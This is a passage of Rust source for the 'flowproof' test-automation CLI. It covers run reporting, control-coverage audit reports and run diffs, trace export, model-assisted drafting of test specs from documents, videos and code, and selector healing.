    cleanup?;

    let result_path = report.write_into(&run_dir).map_err(|e| e.to_string())?;

    // Fold this single flow into a run record beside the spec, so `flowproof
    // audit <dir>` can read its control verdict without re-replaying. Not a
    // partial run: part of a flow passing is no verdict on its control.
    if report.selection.is_none() {
        let dir = spec_dir(spec_path);
        let flow = flow_record_from_report(spec_path, &dir, Some(&spec), &report);
        write_run_record(&dir, vec![flow]);
    }

    if json {
        // The human-readable lines below are a rendering of this same
        // structure — the JSON is the primary output.
        let payload = serde_json::json!({
            "report": report,
            "report_path": result_path,
        });
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
        );
    } else {
        for step in &report.steps {
            let (mark, mut suffix) = match step.status {
                StepStatus::Passed => ("PASS", String::new()),
                StepStatus::Failed => (
                    "FAIL",
                    step.detail
                        .as_deref()
                        .map(step_detail_suffix)
                        .unwrap_or_default(),
                ),
                // A step skipped by a `when:` or a settled `repeat:` says so;
                // the ones skipped behind a failure already have their reason
                // on the line above them.
                StepStatus::Skipped => (
                    "SKIP",
                    step.detail
                        .as_deref()
                        .filter(|why| why.starts_with('`'))
                        .map(step_detail_suffix)
                        .unwrap_or_default(),
                ),
                StepStatus::Errored => (
                    "ERROR",
                    step.detail
                        .as_deref()
                        .map(step_detail_suffix)
                        .unwrap_or_default(),
                ),
            };
            if step.degraded {
                let tier = step.selector_tier.as_deref().unwrap_or("fallback");
                suffix.push_str(&format!(" (matched via {tier} fallback)"));
            }
            println!("  [{mark}] {} {}{suffix}", step.id, step.intent);
        }
        // Point a HUMAN at the human artifact. `result.json` is the machine
        // surface and stays the `--json` payload's `report_path`; the person
        // reading a terminal wants the rendering with the step table, the
        // frames and the recording — and will not find it by guessing, since
        // the bundle sits under a dot-directory Finder hides by default.
        println!(
            "{}: {} ({} ms) -> {}",
            if report.passed { "PASS" } else { "FAIL" },
            report.name,
            report.duration_ms,
            run_dir.join("report.html").display()
        );
        if let Some(range) = &report.selection {
            println!(
                "PARTIAL: {} only — the rest of the flow was not run",
                range.describe()
            );
        }
        if report.degraded {
            println!(
                "DEGRADED: fallback selectors were needed — the app drifted; \
                 run `flowproof heal {}`",
                spec_path.display()
            );
        }
    }
    Ok(if report.passed { EXIT_PASS } else { EXIT_FAIL })
}

fn step_detail_suffix(detail: &str) -> String {
    let mut suffix = format!(" — {detail}");
    if let Some(command) = config_command_for_missing_secret(detail) {
        suffix.push_str(&format!("\n         Run `{command}` to set it."));
    }
    suffix
}

fn config_command_for_missing_secret(detail: &str) -> Option<&'static str> {
    let var = detail
        .strip_prefix("secret ${")?
        .strip_suffix("} is not set in the environment")?;
    if var.starts_with("SAP_") {
        Some("flowproof config sap")
    } else if var.starts_with("FIORI_") {
        Some("flowproof config fiori")
    } else {
        None
    }
}

/// One control's row in the audit report. A rendering of the persisted run
/// record's control row, so the output shape is stable across the record and
/// the CLI.
#[derive(Debug, serde::Serialize)]
struct AuditControl {
    id: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    title: Option<String>,
    flow: String,
    verdict: flowproof_replay::ControlVerdict,
    #[serde(skip_serializing_if = "Option::is_none")]
    reason: Option<String>,
    /// Which control lanes the flow asserted (`egress`, `secret_leak`,
    /// `side_effects`).
    #[serde(skip_serializing_if = "Vec::is_empty")]
    lanes: Vec<String>,
    /// The containment tier the run actually ran under. An `egress` lane
    /// says what was ASSERTED; this says what was ENFORCED, and without it
    /// the two are indistinguishable in the artifact auditors read.
    #[serde(skip_serializing_if = "Option::is_none")]
    containment: Option<String>,
    /// Where the control's proof lives: the trace pointer and any blocked
    /// egress destinations.
    evidence: flowproof_replay::Evidence,
    /// The `${VAR}` names an `assert_no_secret_leak` flow checked - NAMES,
    /// never values. Empty for a flow with no secret-leak assertion.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    secrets_checked: Vec<String>,
    /// What the secret scan actually covered, so nobody mistakes it for a
    /// proof about channels the engine never saw.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    corpus: Vec<String>,
    /// The corpus exclusions, echoed so the report is honest about its gaps.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    excluded: Vec<String>,
}

/// The rendered audit report: a suite's control-bearing flows folded into a
/// stable, diffable coverage map.
#[derive(Debug, serde::Serialize)]
struct AuditReport {
    suite: String,
    run: String,
    controls: Vec<AuditControl>,
}

/// The `corpus` and `excluded` audit lines for a secret-leak scan on `app`.
/// Each flow kind names exactly what it scanned and what it could not, so the
/// report never overstates its reach. The web exclusions are part of the
/// corpus definition, echoed exactly as the OCR exclusion is.
fn secret_scan_corpus_report(app: &str) -> (Vec<String>, Vec<String>) {
    match app {
        "web" => (
            vec![
                "surface text at each step boundary".to_string(),
                "assert_api response bodies".to_string(),
            ],
            vec![
                "transient text between step boundaries (capture is per-step, not continuous)"
                    .to_string(),
                "page source not read as text (hidden fields, HTML comments, data- attributes)"
                    .to_string(),
            ],
        ),
        "api" => (
            vec!["assert_api response bodies".to_string()],
            vec!["channels the engine never observed (server logs, third-party sinks)".to_string()],
        ),
        // agent (and any future corpus-bearing kind): the model boundary.
        _ => (
            vec![
                "model-boundary trajectory (cassette request and response bodies)".to_string(),
                "MCP lanes".to_string(),
                "the side-effects lane, when the run was observed".to_string(),
            ],
            vec!["channels the engine never observed (server logs, third-party sinks)".to_string()],
        ),
    }
}

/// The suite's display name: the directory's file name (canonicalized so a
/// trailing `.` or `..` resolves), falling back to the path as given.
fn suite_name(dir: &Path) -> String {
    dir.canonicalize()
        .ok()
        .and_then(|p| p.file_name().map(|n| n.to_string_lossy().to_string()))
        .unwrap_or_else(|| dir.display().to_string())
}

/// The error shown when audit finds no run record: point the user at `run`
/// rather than silently re-replaying.
fn no_record_error(dir: &Path) -> String {
    format!(
        "no run record under {}/.flowproof/runs - run `flowproof run {}` first, \
         then audit reads the record it wrote",
        dir.display(),
        dir.display()
    )
}

/// Render a persisted run record as the audit control map: the same output
/// shape audit has always emitted, now sourced from the record instead of a
/// re-replay. Only control-bearing flows appear.
fn audit_report_from_record(dir: &Path, record: &flowproof_replay::RunRecord) -> AuditReport {
    let controls = record
        .controls()
        .map(|(flow, control)| AuditControl {
            id: control.id.clone(),
            title: control.title.clone(),
            flow: flow.flow.clone(),
            verdict: control.verdict,
            reason: control.reason.clone(),
            lanes: control.lanes.clone(),
            containment: control.containment.clone(),
            evidence: control.evidence.clone(),
            secrets_checked: control.secrets_checked.clone(),
            corpus: control.corpus.clone(),
            excluded: control.excluded.clone(),
        })
        .collect();
    AuditReport {
        suite: suite_name(dir),
        run: record.run_id.clone(),
        controls,
    }
}

/// `flowproof audit <dir> --since <run-id>`: diff the latest run record
/// against an earlier one, by `control.id`. Emits controls added, removed
/// (present in the older record, gone in the newer - coverage that shrank),
/// and verdict-changed (old -> new). Exits non-zero on a regression.
fn cmd_audit_diff(dir: &Path, json: bool, base_id: &str) -> Result<u8, String> {
    let head = flowproof_replay::RunRecord::latest(dir)
        .map_err(|e| e.to_string())?
        .ok_or_else(|| no_record_error(dir))?;
    let base = flowproof_replay::RunRecord::load(dir, base_id).map_err(|e| {
        format!(
            "no run record '{base_id}' under {}/.flowproof/runs: {e}",
            dir.display()
        )
    })?;
    let diff = flowproof_replay::RunDiff::between(&base, &head);
    let rendered = if json {
        serde_json::to_string_pretty(&diff).map_err(|e| e.to_string())?
    } else {
        serde_yaml::to_string(&diff).map_err(|e| e.to_string())?
    };
    println!("{rendered}");
    // A shrunk coverage map or a control that regressed to `fail` is a CI
    // failure; other changes (new controls, a fixed control) are informational.
    Ok(if diff.is_regression() {
        EXIT_FAIL
    } else {
        EXIT_PASS
    })
}

/// `flowproof export <trace|spec>`: convert a trace to another tool's test
/// format. Warnings go to stderr so stdout stays a clean document to pipe.
fn cmd_export(path: &Path, format: ExportFormat, out: Option<&Path>) -> Result<u8, String> {
    let is_spec = path.extension().is_some_and(|e| e == "yaml" || e == "yml");
    let trace = if is_spec {
        default_trace_path(path)
    } else {
        path.to_path_buf()
    };
    let (header, steps) = flowproof_replay::load_trace(&trace).map_err(|e| e.to_string())?;
    let ExportFormat::ToscaJson = format;
    let export = flowproof_trace::tosca::export(&header, &steps)?;
    for warning in &export.warnings {
        eprintln!("warning: {warning}");
    }
    let rendered = serde_json::to_string_pretty(&export.testcase).map_err(|e| e.to_string())?;
    match out {
        Some(out) => std::fs::write(out, rendered + "\n")
            .map_err(|e| format!("cannot write {}: {e}", out.display()))?,
        None => println!("{rendered}"),
    }
    Ok(EXIT_PASS)
}

/// `flowproof audit <dir>`: render a suite's control-coverage map by READING
/// the persisted run record `flowproof run` wrote (never re-replaying). The
/// latest record by default, a specific one with `--run <id>`, or a cross-run
/// diff with `--since <run-id>`. Emitted as YAML (default) or JSON. When no
/// record exists, a clear error points the user at `run` rather than silently
/// re-replaying.
fn cmd_audit(
    dir: &Path,
    json: bool,
    run: Option<String>,
    since: Option<String>,
) -> Result<u8, String> {
    if !dir.is_dir() {
        return Err(format!(
            "audit runs over a suite directory; {} is not a directory",
            dir.display()
        ));
    }
    if let Some(base_id) = since {
        return cmd_audit_diff(dir, json, &base_id);
    }

    let record = match &run {
        Some(id) => flowproof_replay::RunRecord::load(dir, id).map_err(|e| {
            format!(
                "no run record '{id}' under {}/.flowproof/runs: {e}",
                dir.display()
            )
        })?,
        None => flowproof_replay::RunRecord::latest(dir)
            .map_err(|e| e.to_string())?
            .ok_or_else(|| no_record_error(dir))?,
    };

    let report = audit_report_from_record(dir, &record);
    let any_failed = report
        .controls
        .iter()
        .any(|c| c.verdict == flowproof_replay::ControlVerdict::Fail);
    let rendered = if json {
        serde_json::to_string_pretty(&report).map_err(|e| e.to_string())?
    } else {
        serde_yaml::to_string(&report).map_err(|e| e.to_string())?
    };
    println!("{rendered}");
    Ok(if any_failed { EXIT_FAIL } else { EXIT_PASS })
}

fn cmd_author_from_doc(
    doc: PathBuf,
    app: Option<String>,
    name: Option<String>,
    out: Option<PathBuf>,
    test_case: Vec<String>,
    check: bool,
    json: bool,
) -> Result<u8, String> {
    use flowproof_agent::doc_author;
    if check {
        let found = doc_author::inspect_doc(&doc).map_err(|e| e.to_string())?;
        let steps: usize = found.iter().map(|c| c.steps).sum();
        let with_expected: usize = found.iter().map(|c| c.with_expected).sum();
        if json {
            let cases: Vec<_> = found
                .iter()
                .map(|c| {
                    serde_json::json!({ "name": c.name, "run_id": c.run_id,
                        "steps": c.steps, "with_expected": c.with_expected })
                })
                .collect();
            let report = serde_json::json!({ "steps": steps, "with_expected": with_expected,
                "test_cases": cases });
            println!("{report}");
        } else if found.len() == 1 {
            println!("{steps} steps, {with_expected} with an expected result");
        } else {
            println!(
                "{} test cases, {steps} steps, {with_expected} with an expected result \
                 (choose with --test-case <number>, repeated, or all)",
                found.len()
            );
            for (i, c) in found.iter().enumerate() {
                let name = c.name.as_deref().unwrap_or("(unnamed)");
                let s = if c.steps == 1 { "" } else { "s" };
                println!("{:>3}. {name} ({} step{s})", i + 1, c.steps);
            }
        }
        return Ok(EXIT_PASS);
    }
    // Like record and heal, drafting must see credentials saved by config ai.
    config::seed_env();
    let (Some(app), Some(out)) = (app, out) else {
        return Err("--app and --out are required to draft".into());
    };
    let several = test_case.len() > 1
        || test_case
            .iter()
            .any(|c| c.trim().eq_ignore_ascii_case("all"));
    if several {
        if name.is_some() {
            return Err(
                "--name names one flow; with several test cases each is named after its test case"
                    .into(),
            );
        }
        let opts = doc_author::DocBatchOptions {
            doc,
            app,
            out_dir: out,
            test_cases: test_case,
        };
        return draft_many_from_doc(&opts, json);
    }
    let Some(name) = name else {
        return Err("--name is required to draft one test case".into());
    };
    let opts = doc_author::DocAuthorOptions {
        doc,
        app,
        name,
        out,
        test_case: test_case.into_iter().next(),
    };
    let result = doc_author::author_from_doc_with_progress(&opts, &mut |done, total| {
        eprintln!("drafting step {} of {total}", done + 1);
    })
    .map_err(|e| e.to_string())?;
    if json {
        println!("{}", doc_draft_json(&result));
        return Ok(EXIT_PASS);
    }
    println!(
        "draft spec written to {} — DRAFT; review every step (a flagged one needs \
         the live app to resolve it, an assert is a light translation of the \
         document's own wording), then `flowproof record`",
        result.flow.display()
    );
    if let Some(values) = result.values {
        println!(
            "business-data values written to {} — review them; secrets still belong in `flowproof config`",
            values.display()
        );
    }
    Ok(EXIT_PASS)
}

fn cmd_author_from_video(
    video: PathBuf,
    app: Option<String>,
    name: Option<String>,
    url: Option<String>,
    out: Option<PathBuf>,
    check: bool,
    json: bool,
) -> Result<u8, String> {
    use flowproof_adapters::video_frames;
    use flowproof_agent::video_author;
    if check {
        let info = video_frames::probe(&video).map_err(|e| e.to_string())?;
        if json {
            let report = serde_json::json!({ "duration_ms": info.duration_ms,
                "width": info.width, "height": info.height });
            println!("{report}");
        } else {
            println!(
                "{:.1} s, {}x{} — readable; frames are chosen when drafting",
                info.duration_ms as f64 / 1000.0,
                info.width,
                info.height
            );
        }
        return Ok(EXIT_PASS);
    }
    // Like record and heal, drafting must see credentials saved by config ai.
    config::seed_env();
    let (Some(app), Some(name), Some(out)) = (app, name, out) else {
        return Err("--app, --name and --out are required to draft".into());
    };
    let (info, frames) = video_frames::extract(
        &video,
        &video_frames::FrameOptions::default(),
        &mut |done, total| eprintln!("finding frames: sample {} of {total}", done + 1),
    )
    .map_err(|e| e.to_string())?;
    if let Some(k) = info.kept {
        eprintln!(
            "trimmed still edges of the screen, keeping {}x{} at {},{}",
            k.width, k.height, k.x, k.y
        );
    }
    let frames: Vec<video_author::Frame> = frames
        .into_iter()
        .map(|f| video_author::Frame {
            at_ms: f.at_ms,
            jpeg: f.jpeg,
        })
        .collect();
    let opts = video_author::VideoAuthorOptions {
        video,
        app,
        name,
        out,
        url,
        duration_ms: info.duration_ms,
    };
    let kept = info
        .kept
        .map(|k| serde_json::json!({ "x": k.x, "y": k.y, "width": k.width, "height": k.height }));
    draft_from_video_frames(&opts, &frames, kept, json)
}

/// `author-from-video --frames-dir`: the same draft, from the JPEGs and
/// `manifest.json` that `--frames-out` wrote.
fn cmd_author_from_frames_dir(
    dir: &Path,
    app: Option<String>,
    name: Option<String>,
    url: Option<String>,
    out: Option<PathBuf>,
    json: bool,
) -> Result<u8, String> {
    use flowproof_agent::video_author;
    config::seed_env();
    let (Some(app), Some(name), Some(out)) = (app, name, out) else {
        return Err("--app, --name and --out are required to draft".into());
    };
    let manifest_path = dir.join("manifest.json");
    let manifest: serde_json::Value = std::fs::read_to_string(&manifest_path)
        .map_err(|e| format!("{}: {e}", manifest_path.display()))
        .and_then(|text| {
            serde_json::from_str(&text).map_err(|e| format!("{}: {e}", manifest_path.display()))
        })?;
    let listed = manifest["frames"]
        .as_array()
        .ok_or_else(|| format!("{} lists no frames", manifest_path.display()))?;
    let mut frames = Vec::new();
    for entry in listed {
        let (Some(file), Some(at_ms)) = (entry["file"].as_str(), entry["at_ms"].as_u64()) else {
            return Err(format!(
                "{}: a frame needs a file and an at_ms",
                manifest_path.display()
            ));
        };
        // Only a file name: a manifest never reaches outside its folder.
        if file.contains(['/', '\\']) || file.starts_with('.') {
            return Err(format!(
                "{}: {file} is not a file in that folder",
                manifest_path.display()
            ));
        }
        let jpeg = std::fs::read(dir.join(file))
            .map_err(|e| format!("{}: {e}", dir.join(file).display()))?;
        frames.push(video_author::Frame { at_ms, jpeg });
    }
    let opts = video_author::VideoAuthorOptions {
        video: dir.to_path_buf(),
        app,
        name,
        out,
        url,
        duration_ms: manifest["duration_ms"].as_u64().unwrap_or_default(),
    };
    let kept = Some(manifest["kept"].clone()).filter(|k| !k.is_null());
    draft_from_video_frames(&opts, &frames, kept, json)
}

/// The model call and the report, shared by a video and a frames folder.
fn draft_from_video_frames(
    opts: &flowproof_agent::video_author::VideoAuthorOptions,
    frames: &[flowproof_agent::video_author::Frame],
    kept: Option<serde_json::Value>,
    json: bool,
) -> Result<u8, String> {
    use flowproof_agent::video_author;
    eprintln!("reading {} frames", frames.len());
    let result = video_author::author_from_frames(opts, frames).map_err(|e| e.to_string())?;
    if json {
        let mut report = draft_steps_json(&result.lines);
        report["flow"] = serde_json::json!(result.flow);
        report["frames"] = frames.len().into();
        report["duration_ms"] = opts.duration_ms.into();
        if let Some(kept) = kept {
            report["kept"] = kept;
        }
        println!("{report}");
        return Ok(EXIT_PASS);
    }
    println!(
        "draft spec written to {} from {} frames — DRAFT; review every step (a flagged \
         one needs the live app to resolve it) and add at least one assert, then \
         `flowproof record`",
        result.flow.display(),
        frames.len()
    );
    Ok(EXIT_PASS)
}

/// `author-from-video --frames-out`: the frames a draft would be made from,
/// written as `001.jpg`, `002.jpg`, … beside a `manifest.json` that says when
/// each was taken, what part of the screen was kept, and how many changed
/// moments there were before `max_frames` capped them.
fn cmd_video_frames_out(video: &Path, dir: &Path, json: bool) -> Result<u8, String> {
    use flowproof_adapters::video_frames;
    if std::fs::read_dir(dir).is_ok_and(|mut d| d.next().is_some()) {
        return Err(format!(
            "{} is not empty; --frames-out writes into a new or empty folder so \
             frames from two videos never mix",
            dir.display()
        ));
    }
    let opts = video_frames::FrameOptions::default();
    let (info, frames) = video_frames::extract(video, &opts, &mut |done, total| {
        eprintln!("finding frames: sample {} of {total}", done + 1)
    })
    .map_err(|e| e.to_string())?;
    std::fs::create_dir_all(dir).map_err(|e| format!("{}: {e}", dir.display()))?;
    let mut listed = Vec::new();
    for (i, frame) in frames.iter().enumerate() {
        let file = format!("{:03}.jpg", i + 1);
        std::fs::write(dir.join(&file), &frame.jpeg)
            .map_err(|e| format!("{}: {e}", dir.join(&file).display()))?;
        listed.push(serde_json::json!({ "file": file, "at_ms": frame.at_ms }));
    }
    let frame_width = info.width.min(opts.max_width).max(1);
    let frame_height = ((info.height as f64) * (frame_width as f64) / (info.width.max(1) as f64))
        .round()
        .max(1.0) as u32;
    let manifest = serde_json::json!({
        "duration_ms": info.duration_ms,
        "width": info.width,
        "height": info.height,
        "frame_width": frame_width,
        "frame_height": frame_height,
        "kept": info.kept.map(|k| serde_json::json!(
            { "x": k.x, "y": k.y, "width": k.width, "height": k.height })),
        "samples": info.samples,
        "changes": info.changes,
        "max_frames": opts.max_frames,
        "frames": listed,
    });
    let text = serde_json::to_string_pretty(&manifest).map_err(|e| e.to_string())?;
    std::fs::write(dir.join("manifest.json"), text + "\n")
        .map_err(|e| format!("{}: {e}", dir.join("manifest.json").display()))?;
    if json {
        println!("{manifest}");
    } else {
        let dropped = info.changes.saturating_sub(frames.len());
        println!(
            "{} frames written to {}{}",
            frames.len(),
            dir.display(),
            if dropped > 0 {
                format!(
                    " ({dropped} more changed moments were past the {}-frame budget)",
                    opts.max_frames
                )
            } else {
                String::new()
            }
        );
    }
    Ok(EXIT_PASS)
}

/// `{"steps": [...]}`: every drafted line with its kind, the shape
/// `author-from-doc --json` and `author-from-video --json` share.
fn draft_steps_json(lines: &[flowproof_agent::draft_assembly::DraftLine]) -> serde_json::Value {
    use flowproof_agent::draft_assembly::DraftLine;
    let steps: Vec<_> = lines
        .iter()
        .map(|line| {
            let kind = match line {
                DraftLine::Action(_) => "action",
                DraftLine::Assert(_) => "assert",
                DraftLine::Flagged(_) => "flagged",
                DraftLine::OutOfScope(_) => "out_of_scope",
            };
            let mut step = serde_json::json!({ "kind": kind, "text": line.step_text() });
            if let DraftLine::Flagged(observed) | DraftLine::OutOfScope(observed) = line {
                step["observed"] = observed.clone().into();
            }
            step
        })
        .collect();
    serde_json::json!({ "steps": steps })
}

/// One drafted test case as `author-from-doc --json` reports it: the files
/// written and every drafted step with its kind.
fn doc_draft_json(result: &flowproof_agent::doc_author::DocAuthorResult) -> serde_json::Value {
    let mut report = draft_steps_json(&result.lines);
    report["flow"] = serde_json::json!(result.flow);
    report["values"] = serde_json::json!(result.values);
    report["test_case"] = serde_json::json!(result.test_case);
    report
}

/// Several test cases, each into its own flow. Exits 1 when some failed
/// and the rest were drafted, 2 when none were.
fn draft_many_from_doc(
    opts: &flowproof_agent::doc_author::DocBatchOptions,
    json: bool,
) -> Result<u8, String> {
    use flowproof_agent::doc_author;
    let entries =
        doc_author::author_many_from_doc_with_progress(opts, &mut |case, cases, done, total| {
            eprintln!(
                "drafting test case {} of {cases}, step {} of {total}",
                case + 1,
                done + 1
            );
        })
        .map_err(|e| e.to_string())?;
    let (drafted, failed): (Vec<_>, Vec<_>) = entries.iter().partition(|e| e.outcome.is_ok());
    if json {
        let drafts: Vec<_> = drafted
            .iter()
            .filter_map(|e| e.outcome.as_ref().ok())
            .map(doc_draft_json)
            .collect();
        let failed: Vec<_> = failed
            .iter()
            .filter_map(|e| e.outcome.as_ref().err().map(|err| (e, err)))
            .map(|(e, err)| serde_json::json!({ "test_case": e.test_case, "error": err.to_string() }))
            .collect();
        println!(
            "{}",
            serde_json::json!({ "drafts": drafts, "failed": failed })
        );
    } else {
        for entry in &entries {
            let name = entry.test_case.as_deref().unwrap_or("(unnamed)");
            match &entry.outcome {
                Ok(result) => println!("{name}: draft written to {}", result.flow.display()),
                Err(err) => println!("{name}: not drafted: {err}"),
            }
        }
        println!(
            "{} of {} test cases drafted — DRAFTS; review every step (a flagged one needs \
             the live app to resolve it), then `flowproof record` each",
            drafted.len(),
            entries.len()
        );
    }
    Ok(match (drafted.is_empty(), failed.is_empty()) {
        (_, true) => EXIT_PASS,
        (false, false) => EXIT_FAIL,
        (true, false) => EXIT_ERROR,
    })
}

fn cmd_author_from_code(opts: code_author::CodeAuthorOptions, json: bool) -> Result<u8, String> {
    use flowproof_agent::draft_assembly::DraftLine;
    // Like record and heal, drafting must see credentials saved by config ai.
    config::seed_env();
    let result = code_author::author_from_code_with_progress(&opts, &mut |event| match event {
        code_author::CodeAuthorEvent::Reading(file) => eprintln!("reading {file}"),
        code_author::CodeAuthorEvent::Drafting => eprintln!("drafting steps"),
    })
    .map_err(|e| e.to_string())?;
    if !json {
        println!(
            "draft spec written to {} - DRAFT; review every step against the code it \
             cites (a flagged one needs you or the live app), then `flowproof record`",
            result.flow.display()
        );
        return Ok(EXIT_PASS);
    }
    let steps: Vec<_> = result
        .lines
        .iter()
        .map(|l| {
            let kind = match &l.line {
                DraftLine::Action(_) => "action",
                DraftLine::Assert(_) => "assert",
                DraftLine::Flagged(_) => "flagged",
                DraftLine::OutOfScope(_) => "out_of_scope",
            };
            let mut step = serde_json::json!({ "kind": kind, "text": l.line.step_text() });
            if let DraftLine::Flagged(observed) | DraftLine::OutOfScope(observed) = &l.line {
                step["observed"] = observed.clone().into();
            }
            if let Some(src) = &l.source {
                step["source"] = serde_json::json!({ "file": src.file, "line": src.line });
            }
            step
        })
        .collect();
    println!(
        "{}",
        serde_json::json!({ "flow": result.flow, "steps": steps })
    );
    Ok(EXIT_PASS)
}

fn cmd_heal(
    spec_path: &Path,
    trace: Option<PathBuf>,
    values: ValuesArgs,
    apply: bool,
    json: bool,
    author: AuthorArg,
) -> Result<u8, String> {
    // Like record and doctor, heal must see credentials saved by config ai.
    config::seed_env();
    // Heal re-records, so it resolves the flow exactly as record does:
    // values, suite context and identity.
    let (spec, _env_overlay) = load_prepared_spec(spec_path, &values)?;
    let trace_path = trace.unwrap_or_else(|| default_trace_path(spec_path));
    if author == AuthorArg::Auto
        && spec.has_plain_steps()
        && matches!(
            flowproof_agent::ConfiguredModel::from_env_result(),
            Ok(None)
        )
    {
        eprintln!(
            "WARNING: no authoring model is configured; plain steps will try deterministic grammar fallback"
        );
    }
    // Healing re-records the spec against the live app and diffs — so a
    // multi-surface flow heals with the same registry recording uses.
    let mut driver = record_driver(&spec)?;
    let report =
        match flowproof_agent::heal_with_author(&spec, &mut driver, &trace_path, author.into()) {
            Ok(report) => report,
            Err(flowproof_agent::HealError::Record(err)) if json => {
                return record_failure_result(&err.into(), json);
            }
            Err(err) => return Err(err.to_string()),
        };

    finish_heal(&spec.name, &trace_path, report, apply, json)
}

/// `heal --from-run`: repair only the steps a replay reached through a
/// fallback selector. Reads the run's report, needs no live app.
fn cmd_heal_fallbacks(
    spec_path: &Path,
    trace: Option<PathBuf>,
    run: &Path,
    only: &[String],
    apply: bool,
    json: bool,
) -> Result<u8, String> {
    let spec = FlowSpec::load(spec_path).map_err(|e| e.to_string())?;
    let trace_path = trace.unwrap_or_else(|| default_trace_path(spec_path));
    let result = if run.is_dir() {
        run.join("result.json")
    } else {
        run.to_path_buf()
    };
    let text = std::fs::read_to_string(&result)
        .map_err(|e| format!("cannot read {}: {e}", result.display()))?;
    let run_report: flowproof_replay::RunReport = serde_json::from_str(&text)
        .map_err(|e| format!("{} is not a run report: {e}", result.display()))?;
    let (header, _) = flowproof_replay::load_trace(&trace_path).map_err(|e| e.to_string())?;
    // A report from another recording names other steps; repairing from it
    // would move selectors the run never tried.
    if run_report.trace_id != header.trace_id {
        return Err(format!(
            "{} replayed another recording than {}; run the flow again, then repair",
            result.display(),
            trace_path.display()
        ));
    }
    let fallbacks: Vec<flowproof_agent::Fallback> = run_report
        .steps
        .iter()
        .filter(|s| s.degraded && s.status == flowproof_replay::StepStatus::Passed)
        .filter_map(|s| {
            Some(flowproof_agent::Fallback {
                step: s.id.clone(),
                tier: s.selector_tier.clone()?,
            })
        })
        .collect();
    let fallbacks = only_steps(fallbacks, only)?;
    let report =
        flowproof_agent::heal_fallbacks(&trace_path, &fallbacks).map_err(|e| e.to_string())?;
    finish_heal(&spec.name, &trace_path, report, apply, json)
}

/// The fallback repairs a reviewer kept (`--step`), or all of them. A step
/// the run did not reach through a fallback is refused, not ignored: there
/// is nothing to repair there, and a silent skip would read as applied.
fn only_steps(
    fallbacks: Vec<flowproof_agent::Fallback>,
    only: &[String],
) -> Result<Vec<flowproof_agent::Fallback>, String> {
    if only.is_empty() {
        return Ok(fallbacks);
    }
    if let Some(missing) = only
        .iter()
        .find(|id| !fallbacks.iter().any(|f| &f.step == *id))
    {
        return Err(format!(
            "step {missing} did not pass through a fallback on that run; nothing to repair there"
        ));
    }
    Ok(fallbacks
        .into_iter()
        .filter(|f| only.contains(&f.step))
        .collect())
}

/// `heal --apply-proposal`: put the proposal an earlier heal wrote in place
/// of the trace. Re-running heal with `--apply` would record again and could
/// apply something other than what the reviewer saw.
fn cmd_heal_apply_proposal(
    spec_path: &Path,
    trace: Option<PathBuf>,
    json: bool,
) -> Result<u8, String> {
    let trace_path = trace.unwrap_or_else(|| default_trace_path(spec_path));
    let proposal = flowproof_agent::proposed_path(&trace_path);
    if !proposal.is_file() {
        return Err(format!(
            "no proposal to apply: {} does not exist; run `flowproof heal` first",
            proposal.display()
        ));
    }
    std::fs::copy(&proposal, &trace_path).map_err(|e| e.to_string())?;
    std::fs::remove_file(&proposal).map_err(|e| e.to_string())?;
    if json {
        let payload = serde_json::json!({ "applied": true, "trace_path": trace_path });
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
        );
    } else {
        println!("APPLIED: {} updated in place", trace_path.display());
    }
    Ok(EXIT_PASS)
}

/// Apply (when asked) and print a heal report; shared by both heal modes.
fn finish_heal(
    name: &str,
    trace_path: &Path,
    mut report: flowproof_agent::HealReport,
    apply: bool,
    json: bool,
) -> Result<u8, String> {
    let mut applied = false;
    if apply && report.changed {
        if let Some(proposal) = &report.proposed_path {
            std::fs::copy(proposal, trace_path).map_err(|e| e.to_string())?;
            std::fs::remove_file(proposal).map_err(|e| e.to_string())?;
            report.proposed_path = None;
            applied = true;
        }
    }

    if json {
        let payload = serde_json::json!({ "report": report, "applied": applied });
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
        );
    } else {
        for decision in &report.routing {
            println!(
                "  [AUTHOR {}] {}: {}",
                decision.route, decision.step, decision.intent
            );
            if let Some(warning) = &decision.warning {
                eprintln!("WARNING: step {}: {warning}", decision.step);
            }
        }
        if !report.changed {
            println!("HEALTHY: {} — trace matches the live app", name);
        } else {
            for change in &report.steps_changed {
                println!(
                    "  [CHANGED] {} {} ({})",
                    change.id,
                    change.intent,
                    change.fields.join(", ")
                );
            }
            if report.steps_added > 0 || report.steps_removed > 0 {
                println!(
                    "  steps added: {}, removed: {}",
                    report.steps_added, report.steps_removed
                );
            }
            if let Some(page) = &report.diff_html {
                println!("REVIEW: {} (before/after with frames)", page.display());
            }
            if applied {
                println!("APPLIED: {} updated in place", trace_path.display());
            } else if let Some(proposal) = &report.proposed_path {
                println!(
                    "PROPOSED: review {} then apply it with --apply-proposal",
                    proposal.display()
                );
            }
        }
    }
    Ok(if !report.changed || applied {
        EXIT_PASS
    } else {
        EXIT_FAIL
    })
}

/// Run the CLI against `args` (excluding the program name) and return the
/// process exit code. Never panics on user error.
pub fn run_cli<I, T>(args: I) -> u8
where
    I: IntoIterator<Item = T>,
    T: Into<std::ffi::OsString> + Clone,
{
    run_cli_for_engine(args, None)
}

/// Embeddings identify their loaded native engine image for checkpoint
/// compatibility checks. Ordinary binaries use `run_cli` and current_exe.
pub fn run_cli_with_engine<I, T>(args: I, engine_path: PathBuf) -> u8
where
    I: IntoIterator<Item = T>,
    T: Into<std::ffi::OsString> + Clone,
{
    run_cli_for_engine(args, Some(engine_path))
}

fn run_cli_for_engine<I, T>(args: I, engine_path: Option<PathBuf>) -> u8
where
    I: IntoIterator<Item = T>,
    T: Into<std::ffi::OsString> + Clone,
{
    // Force-terminates the shared Chromium process (if `web`-adapter code
    // ever launched one) when this function returns by any path - see
    // `SharedBrowserGuard`'s own doc comment for why this is needed at all
    // (a `static`-held browser has no destructor on normal process exit,
    // and even a graceful CDP close silently swallows failure).
    let _shared_browser_guard = flowproof_adapters::SharedBrowserGuard::new();
    let mut cli = match Cli::try_parse_from(
        std::iter::once(std::ffi::OsString::from("flowproof"))
            .chain(args.into_iter().map(Into::into)),
    ) {
        Ok(cli) => cli,
        Err(e) => {
